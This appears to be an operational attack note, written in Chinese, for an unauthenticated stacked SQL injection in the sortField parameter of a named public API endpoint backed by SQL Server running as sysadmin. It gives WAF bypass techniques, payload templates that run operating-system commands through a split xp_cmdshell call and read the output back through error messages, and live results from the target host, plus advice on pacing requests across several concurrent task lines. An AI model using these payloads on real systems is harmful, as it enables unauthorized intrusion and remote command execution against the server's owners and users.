入口：GET https://apiphp.keledge.com/v1/api/organization-eba/list?deviceToken=11111111-1111-1111-1111-111111111111&ps=1&cp=1&sortField=<payload>&SortType=x

前置：sortField 免鉴权 ORDER BY 堆叠注入，sa/sysadmin，DB=kezhi_server（SQL Server，ODBC Driver 17）。

绕 WAF 要点：
1. DECLARE/SET 变量赋值、0x 十六进制字面量、DELETE、TRUNCATE、FOR XML 均被 WAF 404 拦截，不可用。
2. 直接 EXEC('SELECT 1/0') 可执行（22012 证明）。
3. xp_cmdshell 关键词需拆分：EXEC('... master.dbo.xp_'+'cmdshell ''命令''')
4. 逗号必须 URL 编码（%2C）后才可通过（原始逗号触发中间件列名括号化）。
5. SELECT...FROM 连续组合逐参数扫描：FROM 部分放 SortType 参数（sortField 收尾接 SortType 开头构成完整表达式）。
6. & 符号在查询串层被拆参，命令链用单命令或 PowerShell 分号。
7. 尾部 ' -- ' 吞掉 OFFSET 子句。

命令执行+读回模板（Python）：
- 建表：sortField=Id ASC; EXEC('CREATE TABLE tempdb..z<r>(r NVARCHAR(4000))') --
- 执行：sortField=Id ASC; EXEC('INSERT INTO tempdb..z<r> EXEC master.dbo.xp_'+'cmdshell ''<cmd>''') --
- 逐行读回：sortField=CASE WHEN (1=2) THEN Id ELSE CAST((SELECT TOP 1 r
  SortType=FROM tempdb..z<r> WHERE r IS NOT NULL AND r NOT IN ('已读行1','已读行2')) AS int) END
  → HTTP 500 Code 22018 的 Description 中回显该行内容；无行时报错消失即读完。

实测结果：whoami=nt service\mssqlserver；hostname=iZhy1pzppok1ohZ（阿里云 Windows）；CWD=C:\Windows\system32。

注意：同注入点多任务线共享，请求错峰 ≥5s。